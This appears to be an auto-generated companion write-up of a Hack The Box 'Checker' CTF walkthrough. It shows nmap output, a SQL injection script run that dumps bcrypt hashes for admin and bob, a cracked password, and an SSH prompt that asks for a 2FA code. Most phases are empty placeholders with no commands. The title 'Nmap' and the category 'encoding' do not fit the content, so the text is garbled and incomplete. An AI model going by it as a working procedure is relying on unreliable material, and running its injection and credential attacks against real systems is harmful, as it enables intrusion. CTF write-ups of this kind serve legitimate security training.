# Nmap

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9DAAA110D44372D7`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Hard/Checker/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Checker/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

For the footpath, it is very interesting to use LFI to get the 2FA code. For the root, I am not talented in reverse engineering and binary vulnerable, so please check it from others.

## Concept

For the footpath, it is very interesting to use LFI to get the 2FA code. For the root, I am not talented in reverse engineering and binary vulnerable, so please check it from others.

## Objective

Reproduce the documented solution for Nmap and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, burpsuite, curl, python, file, john, ghidra, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 aa:54:07:41:98:b8:11:b0:78:45:f1:ca:8c:5a:94:2e (ECDSA)
|_  256 8f:2b:f3:22:1e:74:3b:ee:8b:40:17:6c:6c:b1:93:9c (ED25519)
80/tcp   open  http    Apache httpd
|_http-server-header: Apache
|_http-title: 403 Forbidden
8080/tcp open  http    Apache httpd
|_http-server-header: Apache
|_http-title: 403 Forbidden
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
python3 sql_injection.py http://checker.htb:8080/
2025-04-20 09:12:47,926 - INFO - Encontrados 2 usuários no sistema
2025-04-20 09:12:48,216 - INFO - Credenciais obtidas para: admin
2025-04-20 09:12:48,506 - INFO - Credenciais obtidas para: bob

Credenciais encontradas:
admin: $2y$10$lKCae0EIUNj6f96ZnLqnC.LbWqrBQCT1LuHEFht6PmE4yH75rpWya
bob: $2y$10$yMypIj1keU.VAqBI692f..XXn0vfyBL7C1EhOs35G59NxmtpJ/tiy
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** bob:cheerleader

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
ssh reader@checker.htb
(reader@checker.htb) Password:
<REDACTED_SECRET> Verification code:
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Hard/Checker/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Checker/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
